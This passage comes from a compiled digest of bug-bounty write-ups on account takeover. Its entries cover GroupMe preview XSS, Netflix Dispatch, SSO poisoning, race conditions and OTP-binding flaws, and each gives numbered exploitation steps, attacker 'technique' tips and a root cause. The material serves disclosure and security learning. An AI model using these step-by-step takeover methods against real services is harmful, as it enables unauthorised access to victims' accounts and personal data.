6. Technique: (1) response values the client echoes into subsequent requests are trust boundaries - when the server re-trusts a client-controlled identifier, response manipulation becomes a server-side IDOR; (2) at OTP/login steps, diff the response against the follow-up requests: whatever identifier the response carries (customer ID, account number, user id) is the swap candidate; (3) enumerate customer IDs separately (registration leaks, order references, sequential patterns) - the takeover needs a valid victim ID, which is usually the easy half; (4) prove impact with the victim data actually served, not with the tampered response alone.

Root cause: The post-OTP session was bound to a customer identifier taken from the client's subsequent requests rather than from the verified OTP context, so tampering the identifier in the login response redirected all subsequent authenticated calls to the victim's account.

> Source: https://medium.com/@sdarmwal17/exploiting-response-manipulation-for-account-takeover-b19ce1494109

---

## Case-mismatch between the uniqueness check and the write path - overwrite any account

**Target:** web application (HackerOne program; redacted)

**Severity/Bounty:** critical - overwrite of any user account

1. Target the email-update function; adding a victim's email normally fails with an email-already-exists error.
2. First trick - duplicate the email field in the multipart body (victim@example.com first, attacker@example.com second): still rejected (the check sees the victim's address).
3. Second trick - change one character of the victim's email to UPPERCASE (victim@example.com -> victim@Example.com, or cyberar.io -> cyberar.iO): the uniqueness CHECK is case-sensitive and misses the victim's account (no exists error), but the UPDATE path normalizes the address (lowercases) and matches the victim's record.
4. The attacker's email update now OVERWRITES the victim's account - full account takeover through the update path.
5. Technique: (1) when an existence/uniqueness check and the write path normalize differently (case, whitespace, +tags, unicode), the check can be evaded while the write still lands on the victim - probe the check with case variants of a KNOWN address and watch which forms stop returning exists; (2) the variant that passes the check but still resolves to the victim at write time is the takeover payload; (3) duplicate parameter fields (multipart or form) add a second dimension - the checker may read one instance while the updater reads another; (4) run the same case/normalization battery on email change, username change and account-merge endpoints.

Root cause: The email-update endpoint's uniqueness check compared addresses case-sensitively while the write path normalized them, so an uppercase variant of the victim's address passed the check but overwrote the victim's normalized account record.

> Source: https://medium.com/@elcapitano7x/critical-logic-flaw-allows-overwrite-of-any-user-account-015b102e1da7

---

## Missing-fields oracle on an unauthenticated change-password endpoint found via source maps

**Target:** e-commerce site subdomains (redacted; partner accounts affected)

**Severity/Bounty:** significant ATO

1. Recon from the main site surfaces several subdomains; manual injection and business-logic testing on them finds nothing.
2. The app is React-based: append .map to the chunk.js URLs (e.g. static/js/<hash>.chunk.js.map) - the source maps are exposed, giving the full clean unobfuscated source.
3. Reading the reconstructed source reveals internal API functions, including a change-password function and its endpoint URL.
4. Hit the change-password endpoint UNAUTHENTICATED: instead of a 401 or a login redirect, it responds with missing-field errors enumerating exactly which fields are required - proof that no authentication check runs first.
5. Fill in the required fields with a victim's email (harvested from public partner listings - e.g. the site's partner accounts visible on Facebook Marketplace) and a new password of your choice.
6. The endpoint returns 200: the victim's password is changed - account takeover of arbitrary partner accounts.
7. Technique: (1) React apps that ship .map files on their chunks expose their full source - probe .map on every JS chunk before giving up on a quiet surface; (2) an endpoint that answers unauthenticated requests with MISSING-FIELD errors instead of an auth error has no auth middleware - field-enumeration error responses are the oracle; (3) the required-field list in the error IS the recipe for the malicious request; (4) pair the discovered internal endpoint with publicly harvestable identifiers (partner listings, staff directories) to select victims.

Root cause: The change-password endpoint performed no authentication check before validating and applying the password-change fields, and the exposed source map revealed its URL and required parameters.

> Source: https://medium.com/@eduardinholuiz691/discovering-account-takeover-vulnerability-through-source-map-analysis-0cd4038cbc04

---

## Message-request XSS - previews sanitized differently than accepted chats

**Target:** GroupMe (Microsoft)

**Severity/Bounty:** Microsoft bounty; MSRC acknowledgment

1. GroupMe (Microsoft): messages from non-contacts arrive as message requests (a preview state) the recipient can accept or deny; accepted conversations become full chats.
2. Send HTML/JavaScript as a message request: the PREVIEW context renders it unsanitized - stored XSS fires in the recipient's browser while the request is pending.
3. Once the victim accepts or denies the request, the payload stops working - full-chat messages ARE properly sanitized. Keep test accounts from accepting so the surface stays open.
4. First payloads: redirect the victim (e.g. to the signout page) and remove the accept/deny box from the screen so the victim cannot close the request.
5. Escalation recon: GroupMe's 2FA toggle and email-change functions send the stored X-Access-Token in the web request and do NOT require the account password.
6. Master payload (one single message request): grab the token, POST to change the account email to an attacker-chosen address, disable 2FA, and sign the victim out.
7. Password-reset to the new email: complete account takeover, all triggered by the victim reading one unaccepted message request.
8. Technique: (1) pre-acceptance states (message requests, invites, preview cards, modals) are often rendered by a DIFFERENT code path than accepted/normal states - test payloads in every transient state of a messaging or invitation flow; (2) the payload should preserve the weak state - remove the accept/deny controls so the victim cannot transition the conversation into the sanitized state; (3) sensitive account operations that carry a stored token instead of demanding password re-verification convert any XSS into account takeover - enumerate the 2FA/email/password endpoints and check what each one requires; (4) the chain (XSS -> token grab -> email change + 2FA disable -> password reset) is the standard ATO ladder once the token is exposed.

Root cause: GroupMe rendered message-request previews without the sanitization applied to accepted-chat messages, and the email-change/2FA endpoints authenticated with the stored access token alone (no password re-verification), so the preview XSS chained directly into account takeover.

> Source: https://medium.com/@ericdesquivel3/how-almost-sacrificing-a-university-group-project-led-to-a-microsoft-bug-bounty-7e1b4eaabe22

---

## Flood the keyspace - parallel reset requests widen the brute-force window

**Target:** HackerOne target (identity.target.com)

**Severity/Bounty:** victim password changed; triaged informative (DoS objection)

1. Three stacked flaws: (a) password-reset tokens are 14 characters of guessable random lowercase+digits; (b) no rate limit on POST /api/v1/password/forgot; (c) issuing a new reset link does NOT invalidate older tokens - each stays valid for its 5-minute TTL.
2. The 5-minute expiry alone would make single-token brute force infeasible - the trick is to FLOOD: continuously request new reset links for the victim (null payload in Burp Intruder), keeping a large population of simultaneously-valid tokens alive.
3. In parallel, brute-force the password-update endpoint (POST /api/v1/password/forgot/update with authorizationCode = candidate token plus newPassword/newPasswordConfirm) using a generated list of 100,000 random 14-char strings (Python generator + Intruder).
4. Any candidate matching ANY live token returns 200 and changes the victim's password - the flood multiplies the number of valid targets, so per-guess hit probability scales with request rate instead of being pinned to one token.
5. Result: victim account password changed. H1 closed the report as informative - the triager's objection was the request volume (potential DoS) being out of program scope.
6. Technique: (1) when reset tokens are guessable but short-lived, check token REVOCATION on reissue - non-revoking systems let you keep many tokens alive and brute-force the whole live population, not one token; (2) run the two attackers in parallel - one Intruder tab flooding link requests, another cycling candidate tokens against the update endpoint; (3) the strategy converts a small keyspace plus short TTL into a rate race; (4) pitfall: the request volume can be triaged as DoS/out-of-scope - include the math (requests needed vs token space) in the report.

Root cause: Password-reset tokens were generated from a small guessable space, the reset-request endpoint had no rate limit, and previously issued tokens remained valid when new ones were generated, allowing a parallel flood-and-guess attack against the live token population.

> Source: https://0xebn-taimia.medium.com/zero-click-account-take-over-deb0fae7a6c1

---

## grant_type swap on the email-verification endpoint - verify with the password you already know

**Target:** app.redacted.com (team-chat platform with email-domain auto-join)

**Severity/Bounty:** org-wide team access (account creation on arbitrary org emails)

1. The platform auto-joins new accounts to a team group by email domain: registering astute@victimcorp.com adds you to the victimcorp team with read/write access to all team chats and photos - IF you can activate an account on an email you do not own.
2. Registration sends a xxxx-xxxx-xxxx verification code to the email; submit a random wrong code and intercept the verification request.
3. The request carries a grant_type parameter telling the server HOW to verify - flip it from the emailed-code mechanism to the PASSWORD mechanism, supplying your own signup password: the server accepts it and completes verification (the code check is replaced by a credential you already hold).
4. A second gate remained - an activation link emailed to the address - but the API response to the send-activation-link call REFLECTS the link itself, so the account is activated without mailbox access.
5. Result: accounts on any org email, auto-joined to that org's team. Bonus: the activation link carries a content parameter that reflects injected text after the '?' (no XSS/redirect impact on its own).
6. Technique: (1) when a verification step (email code, OTP) has a grant_type/mode/method-style parameter, enumerate the alternative verification mechanisms it names and swap to any mechanism whose secret you already control (your own signup password, an earlier token); (2) treat multi-gate flows as separate checkers - the code check and the activation link each need their own bypass primitive; (3) domain-auto-join (Slack-style team discovery) turns any org-email account creation into org-wide data access - the impact amplifier for verification bypasses.

Root cause: The email-verification API selected its verification mechanism from a client-supplied grant_type parameter, allowing the emailed-code check to be replaced with a password check the attacker already satisfied, and the activation link was leaked in the API response.

> Source: https://medium.com/@prakashchand72/authentication-bypass-mfa-account-takeover-32166aedb3b9

---

## OTP verified as yourself, session repointed to the victim - verification bound to session, not user

**Target:** Intigriti program (no self-registration; low-privilege account required)

**Severity/Bounty:** High + bonus (0-click ATO)

1. Forgot-password flow, 4 APIs: POST /cia/*/recovery/getoptions (returns reset options; issues a NEW IDHUB_JSESSIONID session cookie if yours is empty/expired - with a VALID cookie no new session is issued and the session gets bound to whichever user this getoptions call is for); POST /cia/*/recovery/send (request OTP); POST /cia/*/recovery/verify/email (verify OTP); POST /cia/*/recovery/reset (set the new password - only the password parameter is required).
2. Failed attempts mapped first: OTP brute force dies at 10 failed validations (the OTP goes terminal); skipping verify and calling reset directly fails; re-requesting the OTP after 9 failures does not reset the counter (one OTP per user per 30 minutes); getting a NEW session after 9 failures does not reset the counter either - the failure counter is bound to the USER, not the session.
3. The working chain - the server checks whether the SESSION is OTP-verified, not whether the USER verified the OTP, and a valid session can be repointed to a different user via getoptions: (a) as the attacker, request an OTP for your own account and verify it successfully; save that OTP-verified session cookie.
4. (b) With the saved session, call getoptions for the VICTIM - the session is repointed to the victim's account.
5. (c) With the saved session, call the OTP-request for the victim - the server also requires that the target user has a live, generated OTP; this step satisfies that check mechanically (the attacker never needs to read the code).
6. (d) With the saved session, call reset - the server sees an OTP-verified session plus a live OTP for the user, and changes the VICTIM's password. Log in as the victim.
7. 0-click full account takeover (no victim interaction; requires a low-privilege account since the app has no self-registration). High + bonus; fixed the same day.
8. Technique: (1) in multi-step verification flows, determine WHAT the verified flag is bound to (session, user, cookie, token) and WHEN rebinding is possible - an API that re-binds a valid session to a different user (getoptions-style) converts self-verification into victim-verification; (2) a two-check pattern (session-verified + user-has-live-OTP) can be satisfied piecemeal: verify as yourself, then satisfy the victim-side check mechanically by requesting the OTP for them; (3) failed-attempt forensics pay: mapping the exact counter binding (user, not session) is what proved session-rebinding was the only remaining path.

Root cause: The password-reset flow recorded OTP-verification success on the session, later APIs could re-point that session to a different user, and the reset endpoint validated only that the session was OTP-verified and that the target user had a live OTP - allowing an attacker-verified session to reset a victim's password.

> Source: https://dynnyd20.medium.com/0-click-full-account-takeover-9bb6b4d692a9

---

## Self-service enterprise SSO poisoning - link your own Okta to your org and assert the victim's email

**Target:** SaaS platform with per-organization custom SSO (example: Grammarly's hidden Okta option)

**Severity/Bounty:** High/Critical ($$$$ bounty)

1. Enumerate the login surface beyond the visible buttons: many sites show Google/Apple/Facebook SSO but ALSO run hidden custom SSO options (Okta, Auth0 enterprise connections) reachable via the SSO login URL or the org login page.
2. Understand the verification asymmetry: consumer SSO providers (Google/Apple/Facebook) guarantee email ownership; self-hosted enterprise IdPs (your own Okta instance) let you create users with ANY email - no verification step exists.
3. On the target, create your own organization and enable/link custom SSO for it, pointing at an Okta instance you control.
4. In your Okta instance, create a user account with the VICTIM's email (victim@gmail.com).
5. Log in to the target via your custom SSO as that user - the target authenticates you as victim@gmail.com (it trusts the email claim from the linked IdP without verifying the address).
6. Since victim@gmail.com is a member of the victim's organization on the platform, the attacker session can switch into that organization and access its data and functionality.
7. Technique: (1) always probe for hidden enterprise-SSO login paths on SaaS targets (Okta/Auth0 connection buttons not shown in the default UI); (2) if any org can self-link an IdP, the email-claim trust is attacker-controlled - mint any victim address in your IdP; (3) the impact compounds with organization switching - a poisoned identity in your org reaches the victim's org membership; (4) report framing: authorization must bind to the IdP connection/issuer, and enterprise SSO linking must verify control of the asserted domain/email.

Root cause: The platform let any organization self-link a custom SSO IdP and then trusted the IdP's email claims for global identity resolution without verifying email ownership, so an attacker-controlled Okta asserting the victim's address authenticated the attacker as the victim across organizations.

> Source: https://rikeshbaniya.medium.com/account-takeover-using-sso-logins-fa35f28a358b

---

## Demo-to-live zero-click ATO - demo environment mints access codes with the same ID-derived algorithm, replayable against production

**Target:** web app with a public demo environment (demo.redacted.com / separate demo domain, same UI as live)

**Severity/Bounty:** critical (mass zero-click ATO of all live users; FIXED)

1. Enumerate the target's parallel environments: demo.com, demo.redacted.com, staging equivalents - same UI as production means same codebase and often the same token derivation.
2. In the demo environment, test the registration OTP: demo OTPs are hardcoded test values (e.g. always 1234) - register an account with any random phone number.
3. Examine the registration HTTP response: it returns an access_token/access_code derived deterministically from the numeric user ID.
4. Replay the demo-issued access_code against the LIVE environment's OTP-validation endpoint (swap it in for the live OTP validation result).
5. The live environment accepts it and logs you into the live user with that ID - the access_code for demo user 237 equals the one for live user 237 (same encryption algorithm/derivation and shared secret across environments).
6. Register more demo accounts: IDs increment one by one (238, 239, ...) - with a simple script, mint a code per ID and take over every live user from that point (PII, phone, address, ID documents, payment and subscription details).
7. Technique: (1) always enumerate demo/staging twins of the live app and test whether tokens minted there validate against production - a shared codebase plus shared secret means environment isolation exists only at the hostname; (2) fixed demo OTPs (1234) make token minting trivial; (3) deterministic ID-derived tokens (sequential, not random) turn one accepted replay into mass takeover; (4) establish what a token is DERIVED from by creating two accounts and diffing the issued codes.

Root cause: The demo and production environments shared the same token-derivation algorithm and secret, and demo access codes were deterministic functions of the sequential user ID with a hardcoded demo OTP (1234), so any code minted in the demo validated as the corresponding live user's authentication token.

> Source: https://infosecwriteups.com/from-demo-to-live-zero-click-account-takeover-via-the-same-encryption-algorithm-38b6cabfb21e

---

## No-change Save bypasses the role check and rewrites the password - Netflix Dispatch admin ATO via field-diff-gated authorization

**Target:** Netflix Dispatch (open-source incident management, default Basic auth provider; Netflix bug bounty, patched)

**Severity/Bounty:** medium on secondary open-source target (0-click admin ATO incl. integration secrets)

1. Pick an open-source in-scope project with a documented security history (check the vendor's security bulletins - past advisories show where the bugs live and which fixes may have regressed).
2. Build the app from scratch following the out-of-scope docker-compose.yml steps manually (docker configurations are often out of scope; replicate the compose steps natively so reports stay in scope and triagers can reproduce).
3. Enable observability before hunting: pgAudit on PostgreSQL to monitor every query in real time, plus the app's debug mode for verbose errors.
4. Self-register under the default Basic provider (lowest role, Member) and explore the RBAC: confirm only Owner can edit other users' roles (changing a role returns 403).
5. Open the Edit page of ANY user (including Administrators) and press Save WITHOUT changing any field - the response is 'User updated successfully'.
6. Check pgAudit: the save executed an UPDATE that touched the PASSWORD column - the no-change save still runs the full update path.
7. Read the source: the permission check only runs when the Role field differs; the code sets user_in.password = None intending 'no password change', but the value is stored/hashed as the literal string 'None' - so every save resets the victim's password to 'None'.
8. Log in as the victim (any admin) with password 'None' - 0-click account takeover; admins also see integration plugin secrets.
9. Technique: (1) authorization gated on field-DIFF (the check only fires when the protected attribute changes) is bypassed by a no-op save - always click Save on other users' edit forms with no changes and watch the DB writes; (2) observe the DB (pgAudit) while exercising UI actions to catch hidden writes the UI never mentions; (3) None-vs-'None' type confusion inside security fixes is a recurring patch-regression pattern - re-test the fix commits of old advisories; (4) open-source targets: replicate docker-compose manually, monitor SQL live, and read the diff of every past security fix.

Root cause: The user-update endpoint validated the role-change permission only when the submitted role differed from the current one, while the unconditional update path still executed with user_in.password = None being hashed as the string 'None', so any low-privileged user could reset any account's password (including administrators) by saving the victim's unchanged edit form.

> Source: https://ltsirkov.medium.com/0-click-admin-account-takeover-in-netflix-dispatch-project-feec37326004

---

## Duplicate registration of an existing email takes over the live account - no uniqueness check at signup

**Target:** web application with email-based accounts (accepted High)

**Severity/Bounty:** high (1,500 EUR)

1. Create a victim account (xyz@account.com) and place some orders / add data so the identity has live records.
2. From a different session (new browser profile / incognito), register a NEW account using the exact same email xyz@account.com.
3. The registration succeeds - no duplicate-email error, no verification block; the platform creates a second account bound to the same email identity.
4. The new registration resolves to the victim's data: the attacker sees the victim's orders and personal data, can change the password, and gains full account access.
5. Change the password - the victim is locked out; total takeover.
6. Technique: (1) always attempt to register an email that is ALREADY in active use - most platforms reject it, but a missing uniqueness check (or a check that only guards one of several registration endpoints) turns signup into an instant ATO of live accounts; (2) distinct from pre-ATO (claiming not-yet-registered emails) - this hits accounts that already exist with data; (3) test every registration path (web form, mobile API, social-login linking) since the uniqueness check may exist on only one.

Root cause: The registration flow did not enforce email uniqueness against existing accounts, so a duplicate account could be created for an email already bound to a live victim account, inheriting access to its data.

> Source: https://balook.medium.com/account-takeover-via-duplicate-registration-a-1500-euro-jackpot-2912c23b3ac4

---

## Dual-link email change leaks both confirm tokens in either response - admin-mediated email swap becomes managed-user ATO

**Target:** SaaS app with organisations, roles and user management (accepted Critical P1)

**Severity/Bounty:** critical P1 (escalated from a P5 email-verification bypass)

1. Test the email-change flow: the app sends TWO verification links - one to the old address (/authorize-email-change/{token}) and one to the new address (/confirm-email-change/{token}) - and both must be clicked to complete the change.
2. Inspect the response after clicking EITHER link: both verification tokens are exposed in the response body, so possession of either link completes the change (standalone: email-verification bypass, usually graded P5).
3. Self-service exploit: change your email to victim@email.com, click the link in your own inbox, harvest BOTH tokens from the response, call /confirm-email-change/{leaked-token} - the email changes without the victim ever confirming.
4. Escalate through user management: org admins can manage other users' email addresses. As admin, change a victim user's email to an attacker-controlled address.
5. One verification link goes to the attacker's inbox; capture the leaked confirm token from the HTTP response and confirm the change - the victim's account is now bound to the attacker's email.
6. Trigger a password reset for the new email address and complete it - full account takeover of an arbitrary org member.
7. Variant for external users: invite a victim to your organisation; when they click the invite link, trigger the email change and hijack the account before their first sign-in.
8. Technique: (1) email-change flows with dual-link confirmation are one bug away from ATO - check whether either confirmation response leaks both tokens; (2) chain email-verification bypasses with ADMIN-MEDIATED user management (admin changes victim email + leaked confirm token + password reset = direct ATO, P5 -> P1); (3) test reset-password link binding while an email change is pending, and race two users requesting the same address change; (4) invites + email changes = hijack accounts before first login.

Root cause: The email-change confirmation endpoint returned both the authorize and confirm verification tokens in its HTTP response, and the organisation user-management feature let admins initiate email changes for other users, so the leaked confirm token allowed linking any victim's account to an attacker-controlled address followed by a password reset.

> Source: https://medium.com/@kalvik/account-takeover-via-leaked-email-verification-token-2612fef3e2d4

---

## Ownership-claim OTP validated against uuid but not the profile being claimed - swap the profile_id while keeping your own uuid and code

**Target:** profile/entry publishing platform (bookings, products, customer data; bounty rewarded; co-discovered with L0Ay who found the endpoint)

**Severity/Bounty:** bounty rewarded (full takeover of any profile, 0-click)

1. Find the ownership-claim flow: profiles ("entries") have an Edit Entry button that tells non-owners to take ownership; claiming emails the owner a code, validated at /claiming/{profile_id}/verified_claims/{uuid}.
2. Note the constraints: the OTP expires in 5 minutes, allows only 3 attempts, the uuid is unguessable, and there is no email parameter to pollute - the standard OTP battery fails.
3. Send a claim code to YOUR OWN profile: the server generates a uuid bound to that OTP and stores the pair, e.g. /claiming/{my_profile_id}/verified_claims/{uuid_created_for_me}.
4. Keep your uuid and your OTP, but change the profile_id in the URL to the VICTIM's: /claiming/{victim_profile_id}/verified_claims/{uuid_created_for_me} - submit your own OTP code.
5. The validation succeeds: the backend queries the token table by OTP + uuid only (SELECT * FROM tokens WHERE OTP = ? AND uuid = ?) without checking profile_id - you gain ownership of any profile id you type.
6. Impact: full panel access to any profile - manage content, contact info, customer data (bounty rewarded).
7. Technique: (1) for any claim/verify flow where the token arrives by email or SMS, map WHICH identifiers the validation query actually binds - request a token on YOUR object, then replay it against the VICTIM's object id in the URL/body; (2) the unguessable uuid and short-lived OTP look like strong controls but only cover the token half - the object half of the binding is the part developers forget; (3) mitigations to suggest: bind profile_id in the query AND delete the OTP row after success/expiry/attempt-limit; (4) pair-testing own-object/victim-object IS the discriminating test - the same code failing on the victim's uuid but passing on yours proves the missing binding.

Root cause: The claim-verification endpoint validated the submitted OTP against the uuid in the URL but never checked that the token was issued for the profile_id being claimed, allowing an attacker to use a code obtained for their own profile to take ownership of any other profile.

> Source: https://itsahmedatef.medium.com/how-i-got-a-zero-click-account-takeover-bounty-using-nothing-but-logic-11a3ae151376

---

## Race two parallel email-change requests - clicking your own confirmation link confirms the victim's email on your account

**Target:** app with email+password and Google OAuth signup (HackerOne public program; initially rated low, upgraded after the interaction-free chain)

**Severity/Bounty:** upgraded after full chain (Google-OAuth login as victim, victim locked out)

1. Map the signup models: email+password accounts can change their email in settings; Google-OAuth accounts have the email-change option DISABLED in the frontend only.
2. Intercept a profile-update request from a normal account and find the email parameter (user[email]); replay it from the Google-OAuth account with user[email]=victim@gmail.com - the backend accepts it (302) despite the UI block.
3. Blocker: the change sends a confirmation email to the victim - until the victim clicks, the account is not taken over (initially reported, rated LOW for needing interaction).
4. Race the confirmation: put TWO email-change requests in a Burp Repeater group and send them in parallel - one to victim@gmail.com, one to attacker@gmail.com. The server processes both; both confirmation emails go out; the pending-change slot ends up holding whichever email was written last.
5. Click ONLY the confirmation link that arrived in YOUR OWN inbox (attacker@gmail.com) - due to the race, the system confirms the currently-pending email, which is the victim's: your account becomes victim@gmail.com.
6. Log out and sign back in with Google OAuth: you are now fully logged into the account bound to victim@gmail.com; the victim cannot sign up or recover (the email is linked to the attacker's Google identity).
7. Technique: (1) when a confirmation link gates an email change, race two changes with different addresses and click only YOUR link - the token often validates the account's pending state, not the specific address it was issued for; (2) UI-disabled options on OAuth accounts are frontend-only - always replay the underlying parameter; (3) severity ladder: interaction-required findings get re-graded once you remove the interaction - keep pushing the bypass after the first low rating; (4) verify from the victim side (a second tester/account) and record the PoC before updating the report.

Root cause: The email-change confirmation logic validated the clicked token against the account's single pending-change slot rather than the specific email address the token was issued for, and the backend accepted email changes from OAuth accounts that the frontend disabled, so racing two changes let the attacker's own confirmation click validate the victim's email address onto the attacker's account.

> Source: https://medium.com/@yassentaalab51/race-condtion-logic-bug-lead-to-pre-ato-4fb85dfb4bcc
